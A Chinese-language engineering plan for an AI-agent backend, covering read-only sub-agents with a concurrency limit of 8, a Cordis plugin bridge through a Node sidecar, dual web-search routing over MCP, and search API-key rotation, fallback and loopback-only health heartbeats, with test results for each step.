# 计划 v1.3：主智能体 + 子智能体（并发上限 8）+ Cordis 插件桥（A+C 已落地）+ 双路联网（fast / cordis）

> 状态：**v1.3**（v1.2 的增量版）。v1.2 的内容全部保留（P0-1~P0-4 结论、契约 v1.4、验收断言），本版只**追加**"双路联网"能力并**更正**两处已被实测推翻的假设（§0.6）。Cordis 桥不再"待择路线"：**A+C 已实现并验收通过**（Linux 用 pycordis / Windows 用自建 sidecar，同一 `CordisBridge` 接口，`CORDIS_ENABLED` 默认 0）。
> 已锁定的 4 个决策（你刚拍板）：D1 只开模型自主三件套；D2 子智能体只读 + 禁止递归；D3 并发 8、超限直接拒绝；D4 只做列表+状态+最终结果。
> 依据：对已安装 `super-agent-sdk 0.0.39` 原生扩展的符号/字符串探测（§1），子智能体是**内核自带能力**。

---

## 0. P0 探针结论（已跑完，改变了实现路径）

| 问题 | 结论 | 证据 |
|---|---|---|
| P0-1 内核子智能体能否被 Python 嵌入方开启 | **不能**：工具名被静默丢弃；RPC 33 条命令无子智能体；settings 四种形状无效 | `docs/sdk-notes.md` §13.1 |
| P0-2 上限 8 在哪配 | **不存在可配上限**——内核实现根本用不了 | 同上 |
| P0-3 子智能体活动是否进父流 | 不适用（没有运行时） | 同上 |
| 附加：9 并发 vLLM 首字延迟 | TTFT 峰值 **0.72s**，没有排队灾难 | `docs/sdk-notes.md` §13.2 |

**路径改为**：在嵌入层自己做——与内核同名同语义的 **MCP 工具 + 后端托管的子会话**。你的 4 个决策（只读 / 禁递归 / 并发 8 拒绝不排队 / 列表+结果）全部不变，且由我们代码保证。


### 0.3 P0-4：pycordis 桥接可行性（已探，结论：**这台 Windows 上跑不起来**）

| 检查项 | 结果 | 证据 |
|---|---|---|
| Node ≥ 22.15 | ✅ v24.16.0（npm 11.13.0） | `node --version` |
| Python ≥ 3.12 | ✅ 3.14.6 | — |
| `pycordis-sdk` 是否存在 | ✅ PyPI 有 1.0.1 / 1.0.0；描述："Write Cordis plugins in Python: a bridge to the original Node Cordis runtime, with HMR"；无 Python 依赖，wheel 内置 cordis 4.1 运行时 | `pip index versions pycordis-sdk` / PyPI JSON |
| 能否安装 | ❌ 本沙箱内 `pip install` 失败：`PermissionError: ...\\Temp\\dsh-*\\pip-unpack-*\\*.whl.metadata`（临时目录权限，与包无关） | 我改为手工解包 wheel 验证 API |
| 能否 import | ✅ 手工 vendoring 后 `import pycordis` 正常，导出 `App/Context/Fiber/plugin/js/to_py` 等 | — |
| **能否启动运行时** | ❌ **`AssertionError: pass_fds not supported on Windows`** | `pycordis/_bridge.py:180` 用 `os.pipe()+pass_fds=`（POSIX 专有）；PyPI 文档明确写 "Linux and macOS." |
| 通信延迟（pycordis 真实 RTT） | ⛔ **无法测**（起不来）。代理测量：自研 Node sidecar 的 NDJSON stdio 往返 **0.224 ms/次**（300 次共 67 ms） | `_p0_4c.py` 实测 |
| 进程生命周期 | pycordis 用 `start_new_session=True`（POSIX 语义）；本沙箱里我实测"父进程退出后 Node 子进程未存活"，但那是 harness 的 job-object 收拢导致的**假阴性**，**不能**当作"Windows 上不会留僵尸"的证据 | 实测记录见汇报 |
| `uvicorn --reload` 下的僵尸风险 | 本沙箱**根本不能用 --reload**（多进程命名管道被禁，见 README §3.3），所以"reload 杀父留子"的场景在本地无法复现 | — |

**结论**：`pycordis` 的进程内桥方案在 **Windows 开发机不可行**（上游只支持 Linux/macOS）。因此 P0-4 给出的不是"延迟数字"，而是**平台分叉必须由你拍板**（见 §0.4）。

### 0.4 四条可落地路线（请择一）

| 选项 | 做法 | 优点 | 代价 |
|---|---|---|---|
| **A（推荐组合 A+C）** | 生产在 **Linux** 用 `pycordis`（原方案）；本机 Windows 用 **我们自己的 Node sidecar**（NDJSON stdio，实测 0.22ms），两者藏在同一层 `cordis_bridge.py` 接口后面 | 生产零妥协；本机可开发可验证；换实现只改传输层 | 要维护两个后端实现（接口一致，代码量约 150 行 sidecar） |
| B | 本机用 **WSL2 / Docker** 起一个 Linux 侧"Cordis 宿主"，后端通过 localhost TCP 调它 | 只用上游 pycordis | 本机 `wsl` 实测 `WSL_E_ACCESSDENIED`、Docker 守护进程未验证；多一层运维与排障 |
| C | 完全不用 pycordis：自研 Node sidecar + 我们在 Node 侧写 Cordis 插件 | 无第三方平台限制 | 放弃"用 Python 写 Cordis 插件"这一卖点 |
| D | 给 pycordis 打 Windows 补丁（把 pipe+pass_fds 换成 localhost TCP），vendor 一份 | 上游能力全保留 | fork 第三方内部实现，升级即重打补丁，我不推荐 |

### 0.5 无论选哪条，下面这些设计不变（你的 3 条增量要求已并入）

1. **安全边界**：Cordis 能力**只给主智能体**。`cordis_bridge` 暴露的代理工具（建议名 `execute_cordis_tool`）只出现在主会话的工具集里；子智能体工具集固定 `read,ls,grep,find`，**永不包含**任何 cordis 工具 → 子智能体调用时必然是"未知工具"，且不触达桥。写权限/破坏性插件一律不暴露给子智能体（这是 D2 的延伸，写进契约 §3.5）。
2. **异步**：pycordis/桥的调用是**同步阻塞**的（文档原文 "Every cross-runtime call blocks"）。在 FastAPI 里一律 `await asyncio.to_thread(...)` 或专用线程池执行，**绝不在事件循环里直接调**；失败要转成工具错误文本回给模型，不许把异常抛进 SSE 循环。
3. **新文件** `backend/app/cordis_bridge.py`：负责启动/回收运行时（**只走 FastAPI lifespan：startup 起、shutdown 关**，不依赖 GC）、插件加载白名单、以及封装 `execute_cordis_tool`。加 `CORDIS_ENABLED=0/1` 开关（默认 0），未安装/未启用时工具不出现，保证现有 100 个后端测试与 119 个前端测试在无 Node 环境也能全绿。
4. **验收追加两条**（进 `scripts/verify_subagents.py`）：
   - 主智能体调一个**安全的只读测试插件**（例如系统信息）能拿到结果，并断言结果字段来自插件而非模型编造；
   - 子智能体尝试调用同一插件 → 必须被拦截：子会话 `get_tools` 里**不存在**该工具，且子智能体收到的是"未知工具/权限不足"类错误，**桥侧无任何调用记录**（用桥的调用计数断言）。
### 0.1 你提的 4 条建议（已并入）

1. 超限回显原始拒绝文本给模型：`spawn_agent` 返回 `isError:true`，文本如 "sub-agent limit reached (8 running: a, b, c). Use wait_agents or reduce the fan-out."；
2. vLLM 并发已压测（9 路 TTFT ≤ 0.72s），无需动 `--max-num-seqs`/`--enable-chunked-prefill`；仍按"首批 3 个、8 只是上限"；
3. 超时(120s)/异常/`wait cancelled` 一律 `state="failed"` 且带 `error`；父回合结束时残留 `running` 也标失败；
4. 加唯一 `id`（`sub-xxxxxxxx`）做 reducer key，`name` 仅展示。

### 0.2 契约 v1.4（取代 §3 草案）

- SSE 事件 `agent`（**快照语义**，每次变化推全量）：
  `{"id","name","state":"spawned|running|finished|failed","task","result","error","turns","duration_ms","model","running","limit","started_at"}`
- `GET /agent/{sid}/agents` → `{session_id, limit, running, agents:[…]}`（面板刷新只靠它重建）；
- `POST /internal/agents`（MCP 专用、仅回环）：`spawn/list/wait/message`；
- 模型可见 4 个工具（`backend/mcp/agents_server.py`）：`spawn_agent` / `check_agents` / `wait_agents` / `send_message`；
- `/stats` 增 `subagents: {count, running, limit, tokens_included}`（子会话我们自管，token 可真聚合）；
- 验收七条见 §5 与 `scripts/verify_subagents.py`（含"超限后模型能自我纠正、不死循环"与"失败不转圈"）。
## 0.6 v1.3 增量：双路联网（fast / cordis）与两处被实测推翻的假设

### 0.6.1 硬事实（2026-11-24 实测，别再复探）

| 事实 | 证据 | 后果 |
|---|---|---|
| **SDK 静默丢弃未知工具名** | `Session.create(tools=["read","web_search_fast","web_search_cordis"])` → `session.tools()` 只返回 `['read']`（签名里 `tools: Iterable[ToolName \| str]` 看着能传任意串，实际按内置名单过滤，**不报错**） | `web_search_fast` / `web_search_cordis` **不能**作为 SDK 原生工具注册；两者都必须经 **MCP** 暴露 |
| MCP 在 SDK 侧只有一个工具 | `get_tools` → `[{"name":"mcp"}]`，调用形如 `{"action":"call","server":<key>,"name":<tool>,"arguments":{…}}` | "两个搜索的命名冲突"在 SDK 层**不存在**；真正的路由发生在模型挑 `server`/`name` 这两个字符串参数上 |
| `@cherrystudio/web-search@0.9.0` 真实存在 | 描述："Portable web search provider protocols with host-owned transports and policies" | 它是 **JS/TS 的"协议+provider 抽象"**，不是 Python 工具；我们复刻其 **provider 协议与语义**（Tavily / DuckDuckGo / Bing 等），**不引入 Node 运行时** |
| Cordis 桥已落地 | `backend/app/cordis_bridge.py`（~15KB）、`backend/cordis/sidecar.mjs`、`backend/mcp/cordis_server.py`；白名单当前仅 `("system_info",)` | 加一个 `search` 能力 = 白名单 + sidecar 实现 + `cordis_server` 参数扩展，**不需要重构桥** |

### 0.6.2 修订后的目标形态

```
主智能体工具面：read, ls, grep, find, mcp
mcp 里挂两个服务器（仅主智能体可见）：
  search        → tool: web_search_fast    （Python 实现，provider 抽象照 cherrystudio 协议）
  cordis        → tool: execute_cordis_tool（插件名 search / dsh-search-hub → 语义上即 web_search_cordis）
子智能体工具面：read, ls, grep, find（**不含 mcp** → 两条搜索能力天然不可达）
```

- **路由不做代码拦截**：两个工具的 `description` 写清适用场景，由模型的 Function Calling 自行选择（你要求的策略，保留）；
- 但**可见性**是硬门禁：普通/工作/外呼三模式已经在 v1.8 契约里用 `mcpServers` 快照控制，搜索服务器按模式挂载即可，不依赖模型自觉；
- **子智能体的隔离断言要改口径**：原写法"子智能体调用时报 tool not found"在当前实现里不成立（子智能体**根本看不到** `mcp` 工具，连调用入口都没有），新断言应为"子智能体 `get_tools()` 里无 `mcp`，且强行让它调 `web_search_fast` 时模型无从发起工具调用"。

### 0.6.4 实现时必须遵守的接口事实（P0-4b 实测，写代码前先看这条）

| 事实 | 正确写法 | 错误写法与后果 |
|---|---|---|
| `CordisBridge` **没有** `execute` | `await bridge.call(tool, args)` | —— |
| `bridge.call` **本身是 `async`**，内部已 `await asyncio.to_thread(self._call_blocking, …)` | 产品代码：`await bridge.call(...)` | ❌ `await asyncio.to_thread(bridge.call, …)` → 把协程丢进线程，返回未 await 的 coroutine → FastAPI 500（`PydanticSerializationError: Unable to serialize unknown type: coroutine`） |
| 同步阻塞体是私有方法 | 探针/反例测阻塞：`await asyncio.to_thread(bridge._call_blocking, tool, args)`（**只跳一层，不要双包**） | 双包 = 上面那个 500 |

**量阻塞的方法学坑**（P0-4b 第一版踩过）：在**被打住的同一个事件循环**里用 `asyncio.sleep` 计时会得到假的小值（定时器在阻塞期间到期、阻塞一结束立刻触发，实测误得 "/health=1.9ms"）。必须：**独立线程 + 线程侧 `time.sleep`** 发请求，并配一个"每 10ms 醒一次、记录最大超时"的循环饥饿探测器。

### 0.6.3 P0 探针重排（v1.2 的编号保留，新增两项）

| 编号 | 内容 | 状态 |
|---|---|---|
| P0-1~P0-3 | 子智能体内核能力 / 事件 / 并发 | ✅ 已完成（§0.1） |
| P0-4 | pycordis 跨平台桥接 | ✅ 已完成（§0.3）：**Windows 上 `pass_fds` 不可用**，故走 sidecar |
| **P0-4b（本版新增）** | **Cordis 生命周期 + `asyncio.to_thread` 延迟**：最小 FastAPI 里在 lifespan 启动/关闭 sidecar，连续 3 次重启验证**无僵尸 node 进程**；异步路由中经 `to_thread` 调用插件的 p50/p95 延迟 | ✅ **已跑（19/19 PASS，我复跑复核）**：3 轮 `0/1/0` 无僵尸；暖态 p50 **2.44ms** / p95 5.26ms；阻塞对比 **5.3ms vs 1246.9ms** |
| **P0-5b（本版新增）** | **双路搜索注册与路由**：两个 MCP 服务器（`search`/`cordis`）同时挂载 → 真模型意图路由；8 并发时主智能体搜索是否被阻塞 | ⚠️ **已跑（EXIT 1，部分失败，结论见 §0.6.5）**：注册无冲突 ✅、子智能体隔离 ✅、MCP 往返未被并发拖慢（1.00×）✅；**按描述自发路由 1/4 不成立** ❌ → **P1 已按决策 A 落地**（渠道清单写进 work/outbound 的 `prompt_suffix`，并挂载 `search` server）：`scripts/verify_search.py` 复测**首调命中 4/4 + 4/4 = 8/8**、整回合零工具调用 **0/8**、子智能体工具集无 `mcp` ✅、无 provider 时结构化错误 ✅ |

## 0.7 文件级改动清单（v1.3 增量，仅新增行）

| 文件 | 状态 | 说明 |
|---|---|---|
| `backend/mcp/search_server.py` | 新 | `web_search_fast`：stdlib stdio MCP；provider 抽象（`tavily` / `ddg_html` / `none`），超时与结果裁剪、来源去重；**无 key 时 fail closed 并给可读原因** |
| `backend/app/tools/search/` | 新 | provider 实现与结果归一化（纯函数，可单测）：`providers.py`、`normalize.py` |
| `backend/app/cordis_bridge.py` | 改 | 白名单加 `search`；`execute(name, args)` 支持搜索类参数；仍全部经 `asyncio.to_thread` |
| `backend/cordis/sidecar.mjs` | 改 | 新增 `search` 插件（HTTP 调用 provider 或桩） |
| `backend/app/mcp_config.py` | 改 | `work`/`outbound` 模式追加 `search` 服务器；`chat` 仍为 `{}` |
| `backend/app/modes.py` | 改 | 上表同步 |
| `scripts/verify_search.py` | 新 | 两路搜索 + 路由 + 隔离断言 |

## 0.8 验收断言（v1.3 增量）

1. **并发不阻塞**：8 个子智能体并发跑长任务时，主智能体调用 `web_search_fast` 的端到端延迟 ≤ 空闲时 p50 的 **2 倍**（并在报告里贴两组数字）；
2. **权限隔离**：子智能体 `get_tools()` **不含 `mcp`**；主智能体可用；模式切到 `chat` 时连主智能体也拿不到 `mcp`（已有断言，复用）；
3. **路由正确性**：真模型在 4 条意图样本上选对 server/name ≥ 3/4（低于则说明 description 写得不够区分，改描述而不是加代码拦截）；
4. **fail closed**：无 provider key 时 `web_search_fast` 返回结构化错误（不是空列表、不是 200 假成功）。

---

### 0.6.5 路由方案的硬事实与三个选项（P0-5b 实测，2026-11-24）

**抓包证据**（本地日志代理，`out/mcp_schema_wire.json`）——模型真正收到的工具清单**只有一项**：

```
- mcp | desc_len=169 | params=['action','server','name','query','uri','arguments']
  desc: "Find and use tools, resources, and prompts from configured MCP servers.
         Start with search or list. Use describe before a tool call when you do not know its input schema."
```

→ **服务器名、以及我们写的两句 description（"快速通用网页搜索…"/"通过 Cordis 插件生态…"）都不在模型的工具清单里**，必须先 `action=search|list|describe` 才看得到（首触 100ms 级，之后 2ms/0.2ms）。首触 `status` 还报 `not-connected, tools: 0`，更容易劝退模型。

**实测后果**（4 条意图 × 4 轮）：首调命中 **2/4、2/4、0/4、1/4**；**16 个回合里 7 个完全没调任何工具**；出现 1 次"口述用了 Cordis 但没真调用"的伪造用法。真实失败模式不是"选错路"，而是**根本不查**。

**并发实测**（我原定的"≤2×"口径是错的）：端到端 3.359s → 8.507s（2.53×），但 **MCP 工具往返恒 0.2ms（1.00×）**，多出的时间 100% 在模型侧排队（单卡 vLLM 8 路并发）。→ 结论改为：**桥接未被并发阻塞**；端到端变慢是模型容量问题，不是架构问题。

**三个可选路线**（待决策，直接决定 P1 怎么写）：

| 选项 | 做法 | 代价 |
|---|---|---|
| **A 系统提示自述渠道** | 在工作模式的 `prompt_suffix` 里写清："可用 MCP 服务器：`search`（快，日常检索）、`cordis`（多源核查）；调用形状 `{action:'call',server,name}`；**未调用工具不得声称已检索**" | 零新增代码路径；命中率靠提示词质量，需再测一轮 |
| **B 后端确定性路由** | 模型只面对一个搜索入口，由后端按规则/小分类器选 fast / cordis | 违背你原定"不做代码层硬拦截"；但最稳 |
| **C 接受一次 discovery** | 每次开新会话首触 `action=list` 拿到清单，再由模型自主选 | 每会话多一次往返（首触 100ms 级），且模型未必愿查 |

**我的建议**：先做 A（它是你原意的自然延伸：路由仍然由模型决定，只是把"看不见的描述"搬进系统提示），并把 §0.8 的路由断言改成"**用带渠道清单的系统提示**后命中 ≥3/4"；若仍达不到，再退到 B。

## 1. 内核有什么（参考；嵌入方用不了）

| 工具（模型可直接调用） | 内核原文描述 | 我们的用法 |
|---|---|---|
| `spawn_agent` | "Start a named child coding agent in the background. Fresh context is the default." | 主智能体派具名子智能体，后台跑 |
| `send_message` | "Send steering guidance to a queued or running child agent." | 对子智能体追加指令（P5 才考虑开放） |
| `followup_task` | "Start a new turn in an idle child agent and keep its existing context." | 对空闲子智能体续跑（同上） |
| `run_workflow` | "Run a dynamic workflow: a script that starts many child agents…" | **本期不做**（D1），二期 |

子智能体系统提示（内核原文）：*"You are child agent <name>. Complete only the assigned task. Return a concise result to the parent agent."*
已知错误语义（内核原文，用来做验收断言）：`the subagent limit of <N> has been reached`、`task name '<x>' already exists`、`subagent '<x>' is still busy`、`unknown subagent target '<x>'`、`wait cancelled`、`the agent failed`。
配置落在 settings 的 `subagents` / `workflows` 段（涉及 `.super/settings.json`、`.subagents/enabled`、`.workflows/enabled`）。

## 2. P0 探针（动手前的 3 个未知，必须先出结论）

| # | 未知 | 探针（只读/实验） | 结论影响 | 探不通的退路 |
|---|---|---|---|---|
| P0-1 | 三件套怎么开启：加进 `Session.create(tools=[...])` 即可，还是必须 `settings.subagents.enabled` | 两种方式各试一次，看 `get_tools` 是否出现 `spawn_agent` | 决定 P1 是"改一行 tools"还是"要固化 settings 文件" | 只能靠 settings：后端启动时**生成/校验**仓库内的 `.super/settings.json`（内容入库，不运行时乱写） |
| P0-2 | **上限 8 在哪配** | 触发超限，读出 `limit of <N>` 的 N；尝试改配置 | 8 是"我们的保证"还是"内核的硬编码" | 硬编码：由后端在提示词+工具层限流，并在文档与本面板显式标注"弱保证" |
| P0-3 | 子智能体活动**是否进父会话事件流**（事件名/字段） | 真模型跑一次 spawn，dump 全部事件类型与字段 | 决定 `agent` 事件是"内核直译"还是"我们要自己拼" | 只有"派发/完成"两点：面板仍可显示状态+结果，但没有中间状态（如实标注） |

**P0 产出**：`docs/sdk-notes.md` §13（原始事件/错误文本 + models.json/settings 片段）。P0 结论若与本文冲突，先改本文再动代码。

## 3. 契约 v1.4（草案，先冻结再实现）

### 3.1 新增 SSE 事件 `agent`（**快照语义**，不是增量）

```json
{"name":"researcher-1","state":"spawned|running|idle|finished|failed",
 "model":"qwen3.8-27b","turns":2,"last_result":"…≤300 字…",
 "error":null,"started_at":1750000000,"duration_ms":8200,"running":3,"limit":8}
```
- **每次状态变化推全量**（因为 8 个子智能体同时输出会放大 `event_lag`，纯增量会丢）；
- `running` = 当前并发数，`limit` = 8：面板直接显示"3/8 运行中"；
- 不参与 `done`/`error` 终态判定，也不缺省塞进回合 `blocks`。

### 3.2 新增只读端点

`GET /agent/{session_id}/agents` → `{"session_id":"s-x","limit":8,"running":3,"agents":[{…同 §3.1 字段…}]}`
- 用途：面板挂载/刷新时重建状态（不依赖事件历史）；404 同现有会话语义。

### 3.3 `/stats` 补两个字段

`"subagents": {"count": 3, "limit": 8, "tokens_included": false}`
- `tokens_included` 取决于 P0 附带结论：**子会话 token 是否计入父 `session_stats()`**。若不聚合，面板显式注明"用量不含子智能体"，不允许静默低估。

### 3.4 不做的部分（本期明确排除）

- 子智能体实时子流（D4）；对子智能体 `send_message`/`followup_task` 的前端入口（D1/D4 之外，二期）；
- `run_workflow`（D1，二期）；
- 递归派发（D2 禁止）。

## 4. 文件级改动清单（预计）

**后端**
| 文件 | 改动 |
|---|---|
| `backend/app/config.py` | +`subagent_tools`（三件套名）、+`subagent_limit=8`、+`subagent_child_tools`（只读集合，**不含**三件套 → 天然禁递归）、+`subagent_timeout=120` |
| `backend/app/main.py` | `_create_session` 把三件套并入 `tools`；+`GET /agent/{sid}/agents`；按 P0-1 结论决定是否生成 `.super/settings.json` |
| `backend/app/agents.py`（新） | 子智能体名册：按 `name` upsert 状态/结果/并发计数，供快照与上限展示 |
| `backend/app/sdk_bridge.py` | 子智能体事件 → `agent` 快照事件（仍是唯一映射点）；未知事件继续忽略 |
| `backend/.env.example` / `docs/sdk-notes.md` | 新配置项说明 / §13 探针结论 |
| `scripts/verify_subagents.py`（新） | 真模型验收（见 §5） |

**前端**
| 文件 | 改动 |
|---|---|
| `frontend/src/types.ts` | +`AgentInfo` / `AgentEvent` 分支 / `SubagentsStat` |
| `frontend/src/lib/sseClient.ts` | +`case "agent"` 解码（`name`+`state` 必填，其余容错） |
| `frontend/src/lib/agents.ts`（新） | 纯 reducer：按 name upsert、状态迁移合法性、并发/上限文案 |
| `frontend/src/components/AgentsPanel.vue`（新） | 列表 + 状态徽标 + `N/8 运行中` + 展开看 `last_result` + 失败原因 |
| `frontend/src/components/AgentPlayground.vue` | 挂面板 + 把 `agent` 事件喂给 reducer + 回合结束清 running |
| `frontend/tests/agents.spec.ts`（新） | 快照 upsert、状态机、上限显示、失败文案、DOM 级（happy-dom）"回合未结束时子智能体列表已渲染" |

## 5. 验收断言（`scripts/verify_subagents.py`，必须逐条 PASS）

1. **能派能收**：真实模型收到"派 3 个子智能体分别统计三处文件"类任务 → 事件流出现 ≥3 个不同 `name` 的状态序列（spawned→running→finished），每个 finished 的 `last_result` 非空。
2. **并发不超 8**：全程采样 `running`，峰值 ≤ 8（用 `GET /agents` 与事件双取）。
3. **超限被拒**：构造"派 10 个"的任务 → 出现 limit 语义（内核原文或我们的 `error`），且从未出现 `running > 8`。
4. **禁递归**：子智能体工具集不含三件套（P0 若无法直接查子会话工具，则以配置 + 提示词为准并在文档标注"强约束来自内核配置"）。
5. **不回归**：`pytest` / `verify_e2e --mode mock` / `verify_ask` / `vitest` / `npm run build` 全绿。
6. **面板可重建**：刷新前端（不重放事件）仅靠 `GET /agents` 就能恢复同样的列表。

## 6. 风险与对策

| 风险 | 现实情况 | 对策 |
|---|---|---|
| 本地 vLLM 只有 tp2，8 并发会排队 | 子智能体是独立会话、各自打同一模型 | 默认并发上限 8，但**首批验收用 3 个**；子智能体回合超时 120s，超时返回部分结果；文档写明"8 是上限不是建议值" |
| token 计量可能不含子会话 | 用量面板读父 `session_stats()` | P0 顺带查；不聚合就在 `/stats` 标 `tokens_included:false` 并在面板注明 |
| `event_lag` 放大 | 8 路同时输出 | `agent` 事件全量快照 + `GET /agents` 兜底重建 |
| 子智能体并行写文件互相踩 | 已按 D2 只读 | 只读集合写死；将来要写权限必须先加"目录隔离" |
| 主智能体误以为派出去了 | 超限被拒时模型可能不理解 | 拒绝文本照内核原文回给模型（不回空），并在面板标红 |

## 7. 执行顺序与门禁

1. **P0 探针**（半天内）→ 出结论报告 → 若与本文冲突，改本文再继续。
2. **P1 后端**（配置 + 三件套 + 名册 + `/agents`）：门禁 = `verify_subagents` 的断言 1/2/3 在 mock 或 fake 下先过。
3. **P2 契约 v1.4 + 映射**：门禁 = 契约测试 + `agent` 快照语义单测。
4. **P3 前端面板**：门禁 = vitest + build + DOM 级"流式期间已渲染"用例（上次那类响应式 bug 的防线）。
5. **P4 真模型联调与治理**：门禁 = §5 六条全 PASS，且我用真实浏览器走一遍"派 3 个子智能体 → 面板显示 3/8 → 各自出结果"。

## 8. 明确不做的事（本期）

`run_workflow` 脚本编排、子智能体实时子流、递归派发、子智能体写权限、子智能体独立模型/推理档 UI（内核支持但本期不暴露）。

---

## 0.9 密钥治理与降级（v1.3 增量：`backend/app/tools/search/governance.py`）

> 状态：已实现并验收（本机 `cd backend && python -m pytest` → **404 passed**，其中 22 条是新加的
> `tests/test_search_governance.py`）。策略全部集中在 `governance.py`（零网络、纯函数可单测），
> `providers.py` 只负责"发请求 + 解析结果"，`main.py` 的改动只有 `/health` 多一行字段。

### 0.9.1 四类上游故障 → 稳定错误码（全部 fail closed）

| 触发 | `error.code` | 语义 |
| --- | --- | --- |
| HTTP 401 / 403 | `search_auth_failed` | 检索密钥无效或已过期，message 指名轮换 `SEARCH_TAVILY_API_KEY`（并给出 NEXT 零重启路径） |
| HTTP 429 | `search_rate_limited` | 上游要求降速，message 给 retry 建议（等 30–60 秒 / 降频 / 换免 key provider） |
| 超时（`httpx.TimeoutException`，含 ConnectTimeout） | `search_timeout` | 上游在超时预算内没响应 |
| DNS / 连接失败（其余 `httpx.HTTPError`） | `search_unreachable` | TCP 层被拦或域名解析不了 |
| 其余非 200（例 500） | `search_http_error`（不变） | 通用上游错误，**不触发降级** |

四类都是 `{"ok":false,"error":{...},"results":[]}`：**绝不返回空列表冒充成功**。
安全细节：401/403 的上游响应体可能回显 key，所以 message 一律是固定文案 —— 不含响应体、不含
key 的任何片段；所有出站文本统一过 `governance.redact()`（把 env 里名字含 KEY/SECRET/TOKEN
的取值原地打码成 `***`）。

### 0.9.2 降级链 `SEARCH_FALLBACK_PROVIDERS`（默认 `bing_html,ddg_html`）

主 provider 出现上面四类故障时按序换下一个；**显式留空 = 关闭降级**（想证明"主路到底行不行"
时必须能关掉）。降级成功要如实标注，不许静默：

```json
{"ok":true,"provider":"bing_html","degraded_from":"tavily",
 "degraded_reason":"search_auth_failed",
 "attempts":[{"provider":"tavily","code":"search_auth_failed"}], "...": "..."}
```

全失败则返回**主 provider 的**错误 + `attempts`（每项 `{provider, code}`），一眼看出每一跳死在
哪个码上。`degraded_reason` 只记"真的试过的那一跳"：被跳过的配置项（例如没有 key 的 tavily）
仍会进 attempts，但不冒充降级原因。`search_no_results` / `search_http_error` 不可降级 —— 换
provider 也救不回来，立刻 fail closed。

### 0.9.3 `/health` 的 `search` 段（零密钥材料）

```json
"search": {"provider":"tavily","configured":true,"fallbacks":["bing_html","ddg_html"],
           "last_ok_at":null,"last_error":null,"key_source":"primary"}
```

`last_ok_at` / `last_error:{code,at}` 是**进程内存**里最近一次 `search()` 的结果快照，不落盘。
注意两个进程：检索实际发生在 MCP 子进程（`mcp/search_server.py`），后端进程只反映它自己发出过
的检索 —— 没跑过就是 `null`，绝不编一个"看起来正常"的健康值。

### 0.9.4 轮换：`SEARCH_TAVILY_API_KEY_NEXT`

主 key 被判 `search_auth_failed` 且配了 NEXT 时，自动用 NEXT **重试一次**；成功即**内存内**切到
NEXT（`/health` 的 `key_source` 变 `"next"`），后续调用不再撞那把已吊销的 key。不落盘、不打印、
不进任何返回值。NEXT 也失败则不切、不假装成功。

线上轮换顺序（这就是设计目的：吊销旧 key 不断流）：

1. 把新 key 写进 `backend/.env` 的 `SEARCH_TAVILY_API_KEY_NEXT`，重启/热载一次（进程读 env）；
2. 观察 `GET /health` 的 `search.key_source` 变成 `"next"`（说明新 key 已被验证通过）；
3. 去上游吊销旧 key —— 此时本进程已只用 NEXT，检索不断；
4. 把 NEXT 的值挪到 `SEARCH_TAVILY_API_KEY`、清空 `_NEXT`，重启（内存态归零，`key_source` 回 `primary`）。

### 0.9.5 本机验收证据（2026-11-26）

* `cd backend && python -m pytest` → **404 passed**（382 基线 + 22 新增；改了两处旧断言：429 的
  通用错误用例改用 503 保留原意、ConnectTimeout 现在归 `search_timeout`；`/health` 的字段全等断言
  补上 `search`）。
* 真网络 + **假 key**：`SEARCH_PROVIDER=tavily` + 假 key + `SEARCH_FALLBACK_PROVIDERS=bing_html`
  → tavily 401 → `search_auth_failed` → 自动降级 bing_html → `ok=true, provider=bing_html,
  degraded_from=tavily, degraded_reason=search_auth_failed, count=3`，返回体里 0 个 key 片段
  （真 key 从未进入这个进程：`load_dotenv` 不覆盖已存在的 env）。
* `GET /health` 实测 `search={provider:tavily, configured:true, fallbacks:[bing_html,ddg_html],
  last_ok_at:null, last_error:null, key_source:primary}`；整个响应体里没有 `sk-` 前缀、没有 8 字符
  以上的假 key 窗口。

## 0.10 搜索心跳打通（v1.3 增量：`/health.search.last_ok_at` 要有真实值）

### 0.10.1 问题

检索实际发生在 **MCP 子进程** `backend/mcp/search_server.py` 里，后端进程的 `/health.search`
只读自己的内存快照 → `last_ok_at` 恒为 `null`。那个 null 是诚实的（没测过就说没测过，见 §0.9.3），
但没用：它分不清"从没检索过"和"检索了但都失败了"。

### 0.10.2 形态：`POST /internal/search-events`（loopback-only）

照 `/internal/cordis` 的写法与日志口径（`is_loopback(request)` → 否则 `403 {"detail":"loopback only"}`）。
body 只有四个字段：`{ok, provider, code?, latency_ms?}`；`ok=false` 时 `code` 必填（缺了 422）。
返回 `{"recorded": true, "last_ok_at": ..., "last_error": ...}`。

`/health` 的 `search` 段 = `health_state()`（配置成什么样）**合并** `stats()`（最近跑成什么样），
新增 `calls_ok / calls_failed`，`last_ok_at / last_error` 由心跳喂出真实值。

### 0.10.3 白名单就是防线：心跳通道不许变成数据泄漏后门

`SearchEventRequest` 上 `model_config = ConfigDict(extra="forbid")`：多出一个 `query` /
`results` / `api_key` 字段一律 **422**（不静默丢弃 —— 静默丢弃会让"发了个 query 出去"这件事
永远没人发现）。端点因此**手写校验**而不是把模型放进签名：FastAPI 的自动 422 会把出错字段的
**值**塞进 `detail[].input` 回显（实测 `"input":"sk-live-..."` 原样出现在响应体里），而这个端点
恰好是"绝不许回显载荷"的那一条；手写后 422 只报 `{type, field, error}`。顺带修正顺序：loopback
在**读 body 之前**判定，外网连"body 合不合法"都拿不到。

### 0.10.4 进程内存态：`record_event` / `stats`

`governance.py` 新增 `record_event(ok, provider, code=None, latency_ms=None)` 与 `stats()`
（`calls_ok / calls_failed / last_ok_at / last_error`），与 `note_ok/note_error` 共用同一把
`threading.Lock`（MCP 子进程的心跳请求与 FastAPI 线程池都可能写）。**成功后保留 `last_error`**：
/health 要能回答"最近失败过吗" —— 一次成功把上一分钟的 `search_auth_failed` 抹成一片绿，是另一种说谎。
计数是单调的，只陈述事实，不替人下"健康/不健康"的结论。

### 0.10.5 子进程：尽力而为，且只发结果元数据

`search_server.heartbeat(payload)` 在每次 `web_search_fast` 之后 POST 一次，`SEARCH_EVENTS_URL`
默认 `http://127.0.0.1:8000/internal/search-events`，超时 **1.5s**。三条硬约束：

1. 只发 `ok / provider / code / latency_ms`，query、命中来源、密钥一个字节都不发；
2. 任何异常（连不上、403、超时）全部吞掉 —— 检索结果不因心跳失败而变样；
3. **不写 stdout**（那是 MCP 协议通道，一行日志就污染帧），要查就开 `SEARCH_DEBUG_LOG`。

### 0.10.6 本机验收证据（2026-11-27）

* `cd backend && python -m pytest` → **423 passed**（404 基线 + 19 新增，全部在
  `tests/test_search_heartbeat.py`，不联网）。
